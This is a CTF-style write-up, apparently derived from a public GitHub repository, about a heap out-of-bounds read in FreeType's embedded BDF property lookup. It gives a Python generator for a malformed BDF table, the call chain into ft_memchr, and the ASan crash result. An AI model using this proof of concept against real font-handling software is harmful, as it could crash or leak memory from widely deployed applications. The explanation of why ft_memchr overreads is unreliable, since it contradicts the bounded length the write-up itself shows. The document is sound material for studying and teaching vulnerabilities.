# VULN#006 — FreeType BDF OOB Read

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-37BDB7D34AE02AC6`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: vuln-research/vuln006-freetype-bdf.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln006-freetype-bdf.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Un service d'inspection de polices charge le fichier de font envoyé par le client et en lit une métadonnée. Il est construit sur FreeType, la bibliothèque open-source de rendu de polices utilisée par Android, iOS (via CoreText), Chrome, et de nombreuses applications. Protocole : envoyer un préfixe de 4 octets big-endian indiquant la taille, suivi des octets bruts du fichier de police. Le service répond avec le résultat de l'inspection.

## Concept

Un service d'inspection de polices charge le fichier de font envoyé par le client et en lit une métadonnée. Il est construit sur FreeType, la bibliothèque open-source de rendu de polices utilisée par Android, iOS (via CoreText), Chrome, et de nombreuses applications. Protocole : envoyer un préfixe de 4 octets big-endian indiquant la taille, suivi des octets bruts du fichier de police. Le service répond avec le résultat de l'inspection.

## Objective

Reproduce the documented solution for VULN#006 — FreeType BDF OOB Read and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Génération de la table BDF malveillante
- 4. Résultat
- Flux de la vulnérabilité
- Flag

## Tools

python, strings, file

## Phases

### analysis: 1. Génération de la table BDF malveillante

Le value est calculé pour pointer 2 octets avant la fin du bloc de strings, forçant ft_memchr à scanner au-delà des limites.

```python
import struct

def build_bdf(pad=60):
    strings = b"FOO\x00" + b"A" * pad
    strings_off, name_off, typ = 22, 0, 0x10
    value = len(strings) - 2
    hdr = struct.pack(">HHI", 0x0001, 1, strings_off)
    strike = struct.pack(">HH", 16, 1)
    entry = struct.pack(">I", name_off) + struct.pack(">H", typ) + struct.pack(">I", value)
    return hdr + strike + entry + strings
```

### analysis: 4. Résultat

Le service détecte le crash (via ASan ou un mécanisme similaire) et retourne le flag.

Documented artifact:
status: crash confirmed (heap-buffer-overflow in embedded BDF property lookup)
FLAG: <REDACTED_FLAG>

### analysis: Flux de la vulnérabilité

Quand value ≈ strings_len, le troisième argument est très petit (1-2 octets). Si le NUL n'est pas trouvé dans cette fenêtre, ft_memchr continue à lire dans la mémoire heap adjacente → heap-buffer-overflow read.

Documented artifact:
FT_Open_Face()
  → tt_face_load_bdf_props()
    → ft_property_string_list()
      → ft_memchr(strings + value, '\0', strings_len - value)

### flag_recovery: Flag

Write-up par k1lls3vr4q — BUG|PWN CTF · VULN#006.*

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `vuln-research/vuln006-freetype-bdf.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/vuln-research/vuln006-freetype-bdf.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
